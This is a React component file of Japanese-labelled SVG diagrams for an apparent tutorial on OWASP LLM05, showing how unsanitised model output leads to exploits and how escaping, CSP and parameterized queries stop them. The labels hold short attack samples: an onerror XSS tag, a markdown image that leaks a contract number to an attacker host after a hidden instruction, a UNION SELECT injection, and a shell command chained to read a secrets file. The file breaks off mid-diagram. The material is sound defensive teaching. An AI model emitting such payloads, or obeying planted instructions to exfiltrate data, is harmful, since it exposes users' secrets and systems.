"use client";

import type {
  Llm05DefenseKind,
  Llm05MacroKind,
  Llm05MechanismKind,
} from "@/lib/owasp/llm05/scenarios";

/**
 * STEP 1: Why improper output handling leads to downstream exploits — borderless SVGs for LLM05.
 */
export function Llm05MechanismIllustration({
  kind,
}: {
  kind: Llm05MechanismKind;
}) {
  if (kind === "raw-html-xss") {
    return (
      <svg
        viewBox="0 0 820 144"
        className="w-full h-auto"
        role="img"
        aria-label="AIが返したスクリプト付きHTMLをそのまま画面へ差し込むとブラウザ上で不正プログラムが動く図"
      >
        <defs>
          <marker id="l5m1-n" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="6" markerHeight="6" orient="auto-start-reverse">
            <path d="M 0 1 L 10 5 L 0 9 z" fill="#71717a" />
          </marker>
          <marker id="l5m1-r" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="6" markerHeight="6" orient="auto-start-reverse">
            <path d="M 0 1 L 10 5 L 0 9 z" fill="#f87171" />
          </marker>
        </defs>

        <text x="6" y="18" fill="#a1a1aa" fontSize="11.5">
          AIの返答をエスケープせずに画面へ差し込むと、ブラウザがプログラムとして実行してしまう
        </text>

        <rect x="6" y="34" width="218" height="96" rx="8" fill="#18181b" />
        <text x="115" y="58" textAnchor="middle" fill="#f4f4f5" fontSize="11.5" fontWeight="600">
          AIが生成した返答
        </text>
        <text x="115" y="78" textAnchor="middle" fill="#fca5a5" fontSize="10">
          &lt;img src=x onerror=&quot;...&quot;&gt;
        </text>
        <text x="115" y="96" textAnchor="middle" fill="#a1a1aa" fontSize="10">
          攻撃者の指定したHTMLタグが
        </text>
        <text x="115" y="112" textAnchor="middle" fill="#a1a1aa" fontSize="10">
          返答の中にそのまま混ざる
        </text>

        <line x1="228" y1="82" x2="262" y2="82" stroke="#f87171" strokeWidth="1.5" markerEnd="url(#l5m1-r)" />

        <rect x="268" y="34" width="234" height="96" rx="8" fill="#18181b" stroke="#ef4444" strokeOpacity="0.45" strokeWidth="1" />
        <text x="385" y="58" textAnchor="middle" fill="#f4f4f5" fontSize="11.5" fontWeight="600">
          無害化せずに画面へ生挿入
        </text>
        <text x="385" y="78" textAnchor="middle" fill="#fca5a5" fontSize="10" fontWeight="600">
          innerHTML へそのまま設定
        </text>
        <text x="385" y="96" textAnchor="middle" fill="#a1a1aa" fontSize="10">
          HTMLエスケープもCSPも未設定
        </text>
        <text x="385" y="114" textAnchor="middle" fill="#a1a1aa" fontSize="9.5">
          ブラウザが命令として解釈する
        </text>

        <line x1="506" y1="82" x2="540" y2="82" stroke="#f87171" strokeWidth="1.5" markerEnd="url(#l5m1-r)" />

        <rect x="546" y="34" width="268" height="96" rx="8" fill="#1f1315" stroke="#ef4444" strokeOpacity="0.5" strokeWidth="1" />
        <text x="680" y="58" textAnchor="middle" fill="#fca5a5" fontSize="11.5" fontWeight="600">
          ブラウザ上で不正プログラム実行
        </text>
        <text x="680" y="78" textAnchor="middle" fill="#d4d4d8" fontSize="10">
          画面を開いた瞬間にスクリプトが動作
        </text>
        <text x="680" y="96" textAnchor="middle" fill="#fca5a5" fontSize="10">
          ログイン情報や操作権限が奪われる
        </text>
        <text x="680" y="114" textAnchor="middle" fill="#a1a1aa" fontSize="9.5">
          クロスサイトスクリプティング（XSS）
        </text>
      </svg>
    );
  }

  if (kind === "markdown-image-leak") {
    return (
      <svg
        viewBox="0 0 820 144"
        className="w-full h-auto"
        role="img"
        aria-label="AI出力に含まれた外部画像URLをブラウザが自動読み込みし、URLパラメータの秘密情報が外部送信される図"
      >
        <defs>
          <marker id="l5m2-r" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="6" markerHeight="6" orient="auto-start-reverse">
            <path d="M 0 1 L 10 5 L 0 9 z" fill="#f87171" />
          </marker>
        </defs>

        <text x="6" y="18" fill="#a1a1aa" fontSize="11.5">
          スクリプトが動かなくても、外部画像の自動読み込みだけでURL内の秘密が外へ送信される
        </text>

        <rect x="6" y="34" width="234" height="96" rx="8" fill="#18181b" />
        <text x="123" y="58" textAnchor="middle" fill="#f4f4f5" fontSize="11.5" fontWeight="600">
          AIが画像タグ入り要約を出力
        </text>
        <text x="123" y="78" textAnchor="middle" fill="#fca5a5" fontSize="9.5">
          ![ok](https://attacker.../p.png?leak=秘密)
        </text>
        <text x="123" y="96" textAnchor="middle" fill="#a1a1aa" fontSize="10">
          外部記事の隠し指示により
        </text>
        <text x="123" y="112" textAnchor="middle" fill="#a1a1aa" fontSize="10">
          会話内の契約番号をURLへ添付
        </text>

        <line x1="244" y1="82" x2="278" y2="82" stroke="#f87171" strokeWidth="1.5" markerEnd="url(#l5m2-r)" />

        <rect x="284" y="34" width="224" height="96" rx="8" fill="#18181b" stroke="#ef4444" strokeOpacity="0.45" strokeWidth="1" />
        <text x="396" y="58" textAnchor="middle" fill="#f4f4f5" fontSize="11.5" fontWeight="600">
          チャット画面が画像を自動取得
        </text>
        <text x="396" y="78" textAnchor="middle" fill="#fca5a5" fontSize="10">
          外部画像URLの制限なし
        </text>
        <text x="396" y="96" textAnchor="middle" fill="#a1a1aa" fontSize="10">
          利用者がクリックしなくても
        </text>
        <text x="396" y="112" textAnchor="middle" fill="#a1a1aa" fontSize="10">
          表示と同時に通信が発生
        </text>

        <line x1="512" y1="82" x2="546" y2="82" stroke="#f87171" strokeWidth="1.5" markerEnd="url(#l5m2-r)" />

        <rect x="552" y="34" width="262" height="96" rx="8" fill="#1f1315" stroke="#ef4444" strokeOpacity="0.5" strokeWidth="1" />
        <text x="683" y="58" textAnchor="middle" fill="#fca5a5" fontSize="11.5" fontWeight="600">
          攻撃者サーバーへ契約番号が流出
        </text>
        <text x="683" y="78" textAnchor="middle" fill="#d4d4d8" fontSize="10">
          アクセスログに leak=ACME-CONTRACT
        </text>
        <text x="683" y="96" textAnchor="middle" fill="#d4d4d8" fontSize="10">
          がそのまま記録され持ち出し完了
        </text>
        <text x="683" y="114" textAnchor="middle" fill="#a1a1aa" fontSize="9.5">
          画面上は1pxの透明画像で気づけない
        </text>
      </svg>
    );
  }

  if (kind === "raw-sql-exec") {
    return (
      <svg
        viewBox="0 0 820 144"
        className="w-full h-auto"
        role="img"
        aria-label="AIが作ったUNION SELECT付きSQLをそのままデータベースへ流した結果、権限外の社員給与テーブルが流出する図"
      >
        <defs>
          <marker id="l5m3-r" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="6" markerHeight="6" orient="auto-start-reverse">
            <path d="M 0 1 L 10 5 L 0 9 z" fill="#f87171" />
          </marker>
        </defs>

        <text x="6" y="18" fill="#a1a1aa" fontSize="11.5">
          AIが作った検索命令文をそのままデータベースへ流すと、別の秘密テーブルまで開かれてしまう
        </text>

        <rect x="6" y="34" width="234" height="96" rx="8" fill="#18181b" />
        <text x="123" y="58" textAnchor="middle" fill="#f4f4f5" fontSize="11.5" fontWeight="600">
          AIが生成した生のSQL文
        </text>
        <text x="123" y="78" textAnchor="middle" fill="#fca5a5" fontSize="9.5">
          ... OR 1=1 UNION SELECT ...
        </text>
        <text x="123" y="96" textAnchor="middle" fill="#fca5a5" fontSize="9.5">
          FROM employees --
        </text>
        <text x="123" y="114" textAnchor="middle" fill="#a1a1aa" fontSize="9.5">
          別テーブル結合の命令が混入
        </text>

        <line x1="244" y1="82" x2="278" y2="82" stroke="#f87171" strokeWidth="1.5" markerEnd="url(#l5m3-r)" />

        <rect x="284" y="34" width="224" height="96" rx="8" fill="#18181b" stroke="#ef4444" strokeOpacity="0.45" strokeWidth="1" />
        <text x="396" y="58" textAnchor="middle" fill="#f4f4f5" fontSize="11.5" fontWeight="600">
          未検証のままDBへ直接実行
        </text>
        <text x="396" y="78" textAnchor="middle" fill="#fca5a5" fontSize="10" fontWeight="600">
          db.executeRaw(aiSql)
        </text>
        <text x="396" y="96" textAnchor="middle" fill="#a1a1aa" fontSize="10">
          パラメータ化もテーブル制限もなし
        </text>
        <text x="396" y="114" textAnchor="middle" fill="#a1a1aa" fontSize="9.5">
          広範なDB権限でそのまま実行
        </text>

        <line x1="512" y1="82" x2="546" y2="82" stroke="#f87171" strokeWidth="1.5" markerEnd="url(#l5m3-r)" />

        <rect x="552" y="34" width="262" height="96" rx="8" fill="#1f1315" stroke="#ef4444" strokeOpacity="0.5" strokeWidth="1" />
        <text x="683" y="58" textAnchor="middle" fill="#fca5a5" fontSize="11.5" fontWeight="600">
          全社員の給与・連絡先が流出
        </text>
        <text x="683" y="78" textAnchor="middle" fill="#d4d4d8" fontSize="10">
          注文一覧の代わりに employees 表の
        </text>
        <text x="683" y="96" textAnchor="middle" fill="#fca5a5" fontSize="10">
          役員給与・メールアドレスを全件返却
        </text>
        <text x="683" y="114" textAnchor="middle" fill="#a1a1aa" fontSize="9.5">
          SQLインジェクション（SQLi）
        </text>
      </svg>
    );
  }

  if (kind === "raw-shell-exec") {
    return (
      <svg
        viewBox="0 0 820 144"
        className="w-full h-auto"
        role="img"
        aria-label="AIが作ったセミコロン連結コマンドをシェルでそのまま実行した結果、サーバーの秘密鍵ファイルが流出する図"
      >
        <defs>
          <marker id="l5m4-r" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="6" markerHeight="6" orient="auto-start-reverse">
            <path d="M 0 1 L 10 5 L 0 9 z" fill="#f87171" />
          </marker>
        </defs>

        <text x="6" y="18" fill="#a1a1aa" fontSize="11.5">
          AIが作ったコマンド文字列をシェルへ渡すと、「;」以降の別の命令までサーバー上で動いてしまう
        </text>

        <rect x="6" y="34" width="234" height="96" rx="8" fill="#18181b" />
        <text x="123" y="58" textAnchor="middle" fill="#f4f4f5" fontSize="11.5" fontWeight="600">
          AIが生成したコマンド文字列
        </text>
        <text x="123" y="78" textAnchor="middle" fill="#a1a1aa" fontSize="9.5">
          cat /var/log/app.log
        </text>
        <text x="123" y="96" textAnchor="middle" fill="#fca5a5" fontSize="9.5" fontWeight="600">
          ; cat /etc/acme/secrets.env
        </text>
        <text x="123" y="114" textAnchor="middle" fill="#a1a1aa" fontSize="9.5">
          区切り記号で秘密読み取りを連結
        </text>

        <line x1="244" y1="82" x2="278" y2="82" stroke="#f87171" strokeWidth="1.5" markerEnd="url(#l5m4-r)" />

        <rect x="284" y="34" width="224" height="96" rx="8" fill="#18181b" stroke="#ef4444" strokeOpacity="0.45" strokeWidth="1" />
        <text x="396" y="58" textAnchor="middle" fill="#f4f4f5" fontSize="11.5" fontWeight="600">
          シェル（sh -c）で直接実行
        </text>
        <text x="396" y="78" textAnchor="middle" fill="#fca5a5" fontSize="10" fontWeight="600">
          execSync(aiCmd, sh)
        </text>
        <text x="396" y="96" textAnchor="middle" fill="#a1a1aa" fontSize="10">
          シェルが「;」を命令の区切りと解釈
        </text>
        <text x="396" y="114" textAnchor="middle" fill="#a1a1aa" fontSize="9.5">
          2つ目の命令もそのまま実行
        </text>

        <line x1="512" y1="82" x2="546" y2="82" stroke="#f87171" strokeWidth="1.5" markerEnd="url(#l5m4-r)" />

        <rect x="552" y="34" width="262" height="96" rx="8" fill="#1f1315" stroke="#ef4444" strokeOpacity="0.5" strokeWidth="1" />
        <text x="683" y="58" textAnchor="middle" fill="#fca5a5" fontSize="11.5" fontWeight="600">
          サーバー秘密鍵が丸見えに
        </text>
        <text x="683" y="78" textAnchor="middle" fill="#d4d4d8" fontSize="10">
          PROD_MASTER_SECRET の中身が出力
        </text>
        <text x="683" y="96" textAnchor="middle" fill="#fca5a5" fontSize="10">
          サーバー乗っ取り（RCE）へ直結
        </text>
        <text x="683" y="114" textAnchor="middle" fill="#a1a1aa" fontSize="9.5">
          OSコマンドインジェクション
        </text>
      </svg>
    );
  }

  return (
    <svg
      viewBox="0 0 820 112"
      className="w-full h-auto"
      role="img"
      aria-label="通常の記号を含む業務回答がHTMLエスケープと固定クエリによって壊れず正確に表示される図"
    >
      <defs>
        <marker id="l5m5-g" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="6" markerHeight="6" orient="auto-start-reverse">
          <path d="M 0 1 L 10 5 L 0 9 z" fill="#34d399" />
        </marker>
      </defs>

      <rect x="6" y="16" width="234" height="80" rx="8" fill="#18181b" />
      <text x="123" y="45" textAnchor="middle" fill="#f4f4f5" fontSize="11.5" fontWeight="600">
        通常記号入りの業務回答
      </text>
      <text x="123" y="66" textAnchor="middle" fill="#a1a1aa" fontSize="10">
        「&lt;重要&gt;」タグや注文件数の案内
      </text>

      <line x1="244" y1="56" x2="284" y2="56" stroke="#34d399" strokeWidth="1.5" markerEnd="url(#l5m5-g)" />

      <rect x="290" y="16" width="236" height="80" rx="8" fill="#18181b" />
      <text x="408" y="45" textAnchor="middle" fill="#f4f4f5" fontSize="11.5" fontWeight="600">
        出力先ごとの正しい無害化
      </text>
      <text x="408" y="66" textAnchor="middle" fill="#a1a1aa" fontSize="10">
        禁止せず安全エスケープ＆固定クエリ
      </text>

      <line x1="530" y1="56" x2="570" y2="56" stroke="#34d399" strokeWidth="1.5" markerEnd="url(#l5m5-g)" />

      <rect x="576" y="16" width="238" height="80" rx="8" fill="#111f1a" stroke="#10b981" strokeOpacity="0.45" strokeWidth="1" />
      <text x="695" y="45" textAnchor="middle" fill="#6ee7b7" fontSize="11.5" fontWeight="600">
        文字化け・誤報ゼロで表示
      </text>
      <text x="695" y="66" textAnchor="middle" fill="#d4d4d8" fontSize="10">
        高い安全性と使いやすさを両立
      </text>
    </svg>
  );
}

/**
 * STEP 2: Micro View — Context-aware output encoding and sink protection for LLM05.
 */
export function Llm05DefenseIllustration({ kind }: { kind: Llm05DefenseKind }) {
  if (kind === "html-escape-csp") {
    return (
      <svg
        viewBox="0 0 820 124"
        className="w-full h-auto"
        role="img"
        aria-label="AI出力の危険タグを検知してHTMLエスケープし、安全なテキスト描画とCSPでスクリプト実行を防ぐ図"
      >
        <defs>
          <marker id="l5d1-g" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="6" markerHeight="6" orient="auto-start-reverse">
            <path d="M 0 1 L 10 5 L 0 9 z" fill="#34d399" />
          </marker>
        </defs>

        <rect x="6" y="20" width="234" height="84" rx="8" fill="#111f1a" stroke="#10b981" strokeOpacity="0.45" strokeWidth="1" />
        <text x="123" y="46" textAnchor="middle" fill="#6ee7b7" fontSize="11.5" fontWeight="600">
          1. 危険HTML構文を検知
        </text>
        <text x="123" y="66" textAnchor="middle" fill="#d4d4d8" fontSize="10">
          scriptタグや onerror= 属性を
        </text>
        <text x="123" y="83" textAnchor="middle" fill="#d4d4d8" fontSize="10">
          描画前に検知して監査ログ記録
        </text>

        <line x1="244" y1="62" x2="280" y2="62" stroke="#34d399" strokeWidth="1.5" markerEnd="url(#l5d1-g)" />

        <rect x="286" y="20" width="248" height="84" rx="8" fill="#111f1a" stroke="#10b981" strokeOpacity="0.45" strokeWidth="1" />
        <text x="410" y="46" textAnchor="middle" fill="#6ee7b7" fontSize="11.5" fontWeight="600">
          2. HTMLエスケープで無害化
        </text>
        <text x="410" y="66" textAnchor="middle" fill="#d4d4d8" fontSize="10">
          &lt; や &gt; を &amp;lt; &amp;gt; へ変換し
        </text>
        <text x="410" y="83" textAnchor="middle" fill="#d4d4d8" fontSize="10">
          ただの文字列として安全に表示
        </text>

        <line x1="538" y1="62" x2="574" y2="62" stroke="#34d399" strokeWidth="1.5" markerEnd="url(#l5d1-g)" />

        <rect x="580" y="20" width="234" height="84" rx="8" fill="#18181b" />
        <text x="697" y="46" textAnchor="middle" fill="#f4f4f5" fontSize="11.5" fontWeight="600">
          3. CSPで実行を二重遮断
        </text>
        <text x="697" y="66" textAnchor="middle" fill="#a1a1aa" fontSize="10">
          script-src &apos;self&apos; により
        </text>
        <text x="697" y="83" textAnchor="middle" fill="#6ee7b7" fontSize="10">
          インラインスクリプト動作ゼロ
        </text>
      </svg>
    );
  }

  if (kind === "md-image-strip-csp") {
    return (
      <svg
        viewBox="0 0 820 124"
        className="w-full h-auto"
        role="img"
        aria-label="未許可の外部Markdown画像URLを除去し、CSPのimg-src制限で外部通信をゼロにする図"
      >
        <defs>
          <marker id="l5d2-g" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="6" markerHeight="6" orient="auto-start-reverse">
            <path d="M 0 1 L 10 5 L 0 9 z" fill="#34d399" />
          </marker>
        </defs>

        <rect x="6" y="20" width="234" height="84" rx="8" fill="#111f1a" stroke="#10b981" strokeOpacity="0.45" strokeWidth="1" />
        <text x="123" y="46" textAnchor="middle" fill="#6ee7b7" fontSize="11.5" fontWeight="600">
          1. 外部画像タグを検知
        </text>
        <text x="123" y="66" textAnchor="middle" fill="#d4d4d8" fontSize="10">
          社内許可ドメイン以外の画像URLを
        </text>
        <text x="123" y="83" textAnchor="middle" fill="#d4d4d8" fontSize="10">
          描画前のパーサで即座に検出
        </text>

        <line x1="244" y1="62" x2="280" y2="62" stroke="#34d399" strokeWidth="1.5" markerEnd="url(#l5d2-g)" />

        <rect x="286" y="20" width="248" height="84" rx="8" fill="#111f1a" stroke="#10b981" strokeOpacity="0.45" strokeWidth="1" />
        <text x="410" y="46" textAnchor="middle" fill="#6ee7b7" fontSize="11.5" fontWeight="600">
          2. 外部画像を安全文字へ置換
        </text>
        <text x="410" y="66" textAnchor="middle" fill="#d4d4d8" fontSize="10">
          「[未許可の外部画像をブロック]」へ
        </text>
        <text x="410" y="83" textAnchor="middle" fill="#d4d4d8" fontSize="10">
          差し替えて自動読み込みを阻止
        </text>

        <line x1="538" y1="62" x2="574" y2="62" stroke="#34d399" strokeWidth="1.5" markerEnd="url(#l5d2-g)" />

        <rect x="580" y="20" width="234" height="84" rx="8" fill="#18181b" />
        <text x="697" y="46" textAnchor="middle" fill="#f4f4f5" fontSize="11.5" fontWeight="600">
          3. CSP img-src で二重防御
        </text>
        <text x="697" y="66" textAnchor="middle" fill="#a1a1aa" fontSize="10">
          ブラウザ側の外部画像通信を閉じ
        </text>
        <text x="697" y="83" textAnchor="middle" fill="#6ee7b7" fontSize="10">
          契約番号の外部送信ゼロを維持
        </text>
      </svg>
    );
  }

  if (kind === "parameterized-query-gate") {
    return (
      <svg
        viewBox="0 0 820 124"
        className="w-full h-auto"
        role="img"
        aria-label="AI生成の生SQLを拒否し、固定のパラメータ化クエリだけでA社注文を安全取得する図"
      >
        <defs>
          <marker id="l5d3-g" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="6" markerHeight="6" orient="auto-start-reverse">
            <path d="M 0 1 L 10 5 L 0 9 z" fill="#34d399" />
          </marker>
        </defs>

        <rect x="6" y="20" width="234" height="84" rx="8" fill="#111f1a" stroke="#10b981" strokeOpacity="0.45" strokeWidth="1" />
        <text x="123" y="46" textAnchor="middle" fill="#6ee7b7" fontSize="11.5" fontWeight="600">
          1. 生SQL実行を拒否
        </text>
        <text x="123" y="66" textAnchor="middle" fill="#d4d4d8" fontSize="10">
          UNION SELECT や権限外テーブル名を
        </text>
        <text x="123" y="83" textAnchor="middle" fill="#d4d4d8" fontSize="10">
          検知して生SQL文字列を破棄
        </text>

        <line x1="244" y1="62" x2="280" y2="62" stroke="#34d399" strokeWidth="1.5" markerEnd="url(#l5d3-g)" />

        <rect x="286" y="20" width="248" height="84" rx="8" fill="#111f1a" stroke="#10b981" strokeOpacity="0.45" strokeWidth="1" />
        <text x="410" y="46" textAnchor="middle" fill="#6ee7b7" fontSize="11.5" fontWeight="600">
          2. 固定パラメータ化クエリ実行
        </text>
        <text x="410" y="66" textAnchor="middle" fill="#d4d4d8" fontSize="10">
          WHERE tenant_id = ? にログイン中の
        </text>
        <text x="410" y="83" textAnchor="middle" fill="#d4d4d8" fontSize="10">
          tenant_a だけを安全バインド
        </text>

        <line x1="538" y1="62" x2="574" y2="62" stroke="#34d399" strokeWidth="1.5" markerEnd="url(#l5d3-g)" />

        <rect x="580" y="20" width="234" height="84" rx="8" fill="#18181b" />
        <text x="697" y="46" textAnchor="middle" fill="#f4f4f5" fontSize="11.5" fontWeight="600">
          3. A社注文2件のみ安全返却
        </text>
        <text x="697" y="66" textAnchor="middle" fill="#a1a1aa" fontSize="10">
          employees テーブルへは到達不能
        </text>
        <text x="697" y="83" textAnchor="middle" fill="#6ee7b7" fontSize="10">
          不正データ流出ゼロを実現
        </text>
      </svg>
    );
  }

  if (kind === "allowlist-no-shell-api") {
    return (
      <svg
        viewBox="0 0 820 124"
        className="w-full h-auto"
        role="img"
        aria-label="シェル記号を検知してsh -cを廃止し、許可ファイル名だけを専用APIで読み取る図"
      >
        <defs>
          <marker id="l5d4-g" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="6" markerHeight="6" orient="auto-start-reverse">
            <path d="M 0 1 L 10 5 L 0 9 z" fill="#34d399" />
          </marker>
        </defs>

        <rect x="6" y="20" width="234" height="84" rx="8" fill="#111f1a" stroke="#10b981" strokeOpacity="0.45" strokeWidth="1" />
        <text x="123" y="46" textAnchor="middle" fill="#6ee7b7" fontSize="11.5" fontWeight="600">
          1. シェル記号・秘密パスを検知
        </text>
        <text x="123" y="66" textAnchor="middle" fill="#d4d4d8" fontSize="10">
          「;」「&amp;&amp;」「/etc/」を含む
        </text>
        <text x="123" y="83" textAnchor="middle" fill="#d4d4d8" fontSize="10">
          コマンド文字列を即時拒否
        </text>

        <line x1="244" y1="62" x2="280" y2="62" stroke="#34d399" strokeWidth="1.5" markerEnd="url(#l5d4-g)" />

        <rect x="286" y="20" width="248" height="84" rx="8" fill="#111f1a" stroke="#10b981" strokeOpacity="0.45" strokeWidth="1" />
        <text x="410" y="46" textAnchor="middle" fill="#6ee7b7" fontSize="11.5" fontWeight="600">
          2. シェル不使用の専用API呼出
        </text>
        <text x="410" y="66" textAnchor="middle" fill="#d4d4d8" fontSize="10">
          許可ファイル名（app.log）のみ受け取り
        </text>
        <text x="410" y="83" textAnchor="middle" fill="#d4d4d8" fontSize="10">
          readAllowedLogFile() で直接読取
        </text>

        <line x1="538" y1="62" x2="574" y2="62" stroke="#34d399" strokeWidth="1.5" markerEnd="url(#l5d4-g)" />

        <rect x="580" y="20" width="234" height="84" rx="8" fill="#18181b" />
        <text x="697" y="46" textAnchor="middle" fill="#f4f4f5" fontSize="11.5" fontWeight="600">
          3. 秘密ファイルへ到達不能
        </text>
        <text x="697" y="66" textAnchor="middle" fill="#a1a1aa" fontSize="10">
          OSコマンド実行がそもそも起きず
        </text>
        <text x="697" y="83" textAnchor="middle" fill="#6ee7b7" fontSize="10">
          サーバー秘密鍵を完全に保護
        </text>
      </svg>
    );
  }

  return (
    <svg
      viewBox="0 0 820 116"
      className="w-full h-auto"
      role="img"
      aria-label="精密な出力検査とHTMLエスケープにより通常記号入り文章をアラート0件で表示する図"
    >
      <defs>
        <marker id="l5d5-g" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="6" markerHeight="6" orient="auto-start-reverse">
          <path d="M 0 1 L 10 5 L 0 9 z" fill="#34d399" />
        </marker>
      </defs>

      <rect x="6" y="18" width="234" height="80" rx="8" fill="#18181b" />
      <text x="123" y="47" textAnchor="middle" fill="#f4f4f5" fontSize="11.5" fontWeight="600">
        1. 危険構文のみ精密判定
      </text>
      <text x="123" y="68" textAnchor="middle" fill="#a1a1aa" fontSize="10">
        「&lt;重要&gt;」は攻撃扱いせず通過
      </text>

      <line x1="244" y1="58" x2="282" y2="58" stroke="#34d399" strokeWidth="1.5" markerEnd="url(#l5d5-g)" />

      <rect x="288" y="18" width="248" height="80" rx="8" fill="#111f1a" stroke="#10b981" strokeOpacity="0.45" strokeWidth="1" />
      <text x="412" y="47" textAnchor="middle" fill="#6ee7b7" fontSize="11.5" fontWeight="600">
        2. HTMLエスケープで安全表示
      </text>
      <text x="412" y="68" textAnchor="middle" fill="#d4d4d8" fontSize="10">
        &amp;lt;重要&amp;gt; として崩れず描画
      </text>

      <line x1="540" y1="58" x2="578" y2="58" stroke="#34d399" strokeWidth="1.5" markerEnd="url(#l5d5-g)" />

      <rect x="584" y="18" width="230" height="80" rx="8" fill="#18181b" />
      <text x="699" y="47" textAnchor="middle" fill="#f4f4f5" fontSize="11.5" fontWeight="600">
        3. 過検知ゼロで業務回答
      </text>
      <text x="699" y="68" textAnchor="middle" fill="#a1a1aa" fontSize="10">
        監査アラート 0件 を維持
      </text>
    </svg>
  );
}

/**
 * STEP 3: Macro View — System-wide downstream sink defenses for LLM05.
 */
export function Llm05MacroIllustration({ kind }: { kind: Llm05MacroKind }) {
  if (kind === "browser-xss-macro") {
    return (
      <svg
        viewBox="0 0 820 206"
        className="w-full h-auto"
        role="img"
        aria-label="CSPレスポンスヘッダ、静的解析での生HTML禁止、HttpOnlyクッキー保護を組み合わせる全体図"
      >
        <defs>
          <marker id="l5mac1-n" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="5.5" markerHeight="5.5" orient="auto-start-reverse">
            <path d="M 0 1 L 10 5 L 0 9 z" fill="#71717a" />
          </marker>
        </defs>

        <text x="6" y="15" fill="#a1a1aa" fontSize="11">
          アプリのHTMLエスケープに加え、ブラウザ側CSP・静的解析・認証クッキー保護を重ねる
        </text>

        <rect x="6" y="34" width="256" height="98" rx="8" fill="#111f1a" stroke="#10b981" strokeOpacity="0.45" strokeWidth="1" />
        <text x="20" y="57" fill="#6ee7b7" fontSize="11.5" fontWeight="600">
          アプリケーション（STEP 2）
        </text>
        <text x="20" y="78" fill="#d4d4d8" fontSize="10">
          ・生HTML挿入（innerHTML）を禁止
        </text>
        <text x="20" y="96" fill="#d4d4d8" fontSize="10">
          ・出力を必ずHTMLエスケープ
        </text>
        <text x="20" y="115" fill="#a1a1aa" fontSize="9.5">
          AIの返答をただの文字として描画
        </text>

        <line x1="266" y1="64" x2="318" y2="54" stroke="#71717a" strokeWidth="1.4" markerEnd="url(#l5mac1-n)" />
        <line x1="266" y1="102" x2="318" y2="116" stroke="#71717a" strokeWidth="1.4" markerEnd="url(#l5mac1-n)" />

        <rect x="324" y="28" width="490" height="54" rx="8" fill="#18181b" stroke="#52525b" strokeWidth="1" />
        <text x="338" y="49" fill="#f4f4f5" fontSize="11.5" fontWeight="600">
          厳格なCSPヘッダによるスクリプト制限
        </text>
        <text x="800" y="48" textAnchor="end" fill="#a1a1aa" fontSize="9.5">
          一般的なセキュリティ対策
        </text>
        <text x="338" y="68" fill="#d4d4d8" fontSize="10">
          インラインスクリプト実行をブラウザ側で遮断（CloudFront ヘッダ）
        </text>

        <rect x="324" y="90" width="490" height="54" rx="8" fill="#18181b" stroke="#52525b" strokeWidth="1" />
        <text x="338" y="111" fill="#f4f4f5" fontSize="11.5" fontWeight="600">
          生HTML禁止の静的解析と共通レンダラ
        </text>
        <text x="800" y="110" textAnchor="end" fill="#a1a1aa" fontSize="9.5">
          一般的なセキュリティ対策
        </text>
        <text x="338" y="130" fill="#d4d4d8" fontSize="10">
          危険なDOM挿入をCIで弾き、安全な共通表示部品へ統一
        </text>

        <line x1="134" y1="134" x2="134" y2="154" stroke="#71717a" strokeWidth="1.2" strokeDasharray="3 3" markerEnd="url(#l5mac1-n)" />
        <line x1="569" y1="146" x2="569" y2="154" stroke="#71717a" strokeWidth="1.2" strokeDasharray="3 3" markerEnd="url(#l5mac1-n)" />

        <rect x="6" y="158" width="808" height="42" rx="8" fill="#18181b" stroke="#52525b" strokeWidth="1" />
        <text x="20" y="177" fill="#f4f4f5" fontSize="11.5" fontWeight="600">
          認証クッキーの HttpOnly・Secure・SameSite 設定
        </text>
        <text x="800" y="176" textAnchor="end" fill="#a1a1aa" fontSize="9.5">
          一般的なセキュリティ対策
        </text>
        <text x="20" y="193" fill="#d4d4d8" fontSize="10">
          JavaScriptからセッション鍵を読み取れない設定にし、万一XSSが起きてもアカウント乗っ取りを防ぐ
        </text>
      </svg>
    );
  }

  if (kind === "markdown-egress-macro") {
    return (
      <svg
        viewBox="0 0 820 206"
        className="w-full h-auto"
        role="img"
        aria-label="CSPのimg-src制限、AIチャット向けMarkdownパーサ制限、外部通信監視を組み合わせる全体図"
      >
        <defs>
          <marker id="l5mac2-n" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="5.5" markerHeight="5.5" orient="auto-start-reverse">
            <path d="M 0 1 L 10 5 L 0 9 z" fill="#71717a" />
          </marker>
        </defs>

        <text x="6" y="15" fill="#a1a1aa" fontSize="11">
          外部画像除去に加え、CSPのimg-src遮断・パーサ機能制限・CSP違反ログ監視を重ねる
        </text>

        <rect x="6" y="34" width="256" height="98" rx="8" fill="#111f1a" stroke="#10b981" strokeOpacity="0.45" strokeWidth="1" />
        <text x="20" y="57" fill="#6ee7b7" fontSize="11.5" fontWeight="600">
          アプリケーション（STEP 2）
        </text>
        <text x="20" y="78" fill="#d4d4d8" fontSize="10">
          ・未許可ドメインの外部画像を除去
        </text>
        <text x="20" y="96" fill="#d4d4d8" fontSize="10">
          ・危険プロトコル（javascript:）禁止
        </text>
        <text x="20" y="115" fill="#a1a1aa" fontSize="9.5">
          自動リクエストによる流出を阻止
        </text>

        <line x1="266" y1="64" x2="318" y2="54" stroke="#71717a" strokeWidth="1.4" markerEnd="url(#l5mac2-n)" />
        <line x1="266" y1="102" x2="318" y2="116" stroke="#71717a" strokeWidth="1.4" markerEnd="url(#l5mac2-n)" />

        <rect x="324" y="28" width="490" height="54" rx="8" fill="#18181b" stroke="#52525b" strokeWidth="1" />
        <text x="338" y="49" fill="#f4f4f5" fontSize="11.5" fontWeight="600">
          CSP img-src による外部画像通信の遮断
        </text>
        <text x="800" y="48" textAnchor="end" fill="#a1a1aa" fontSize="9.5">
          一般的なセキュリティ対策
        </text>
        <text x="338" y="68" fill="#d4d4d8" fontSize="10">
          img-src &apos;self&apos; で外部サーバーへの自動通信をブラウザレベルで遮断
        </text>

        <rect x="324" y="90" width="490" height="54" rx="8" fill="#111f1a" stroke="#10b981" strokeOpacity="0.45" strokeWidth="1" />
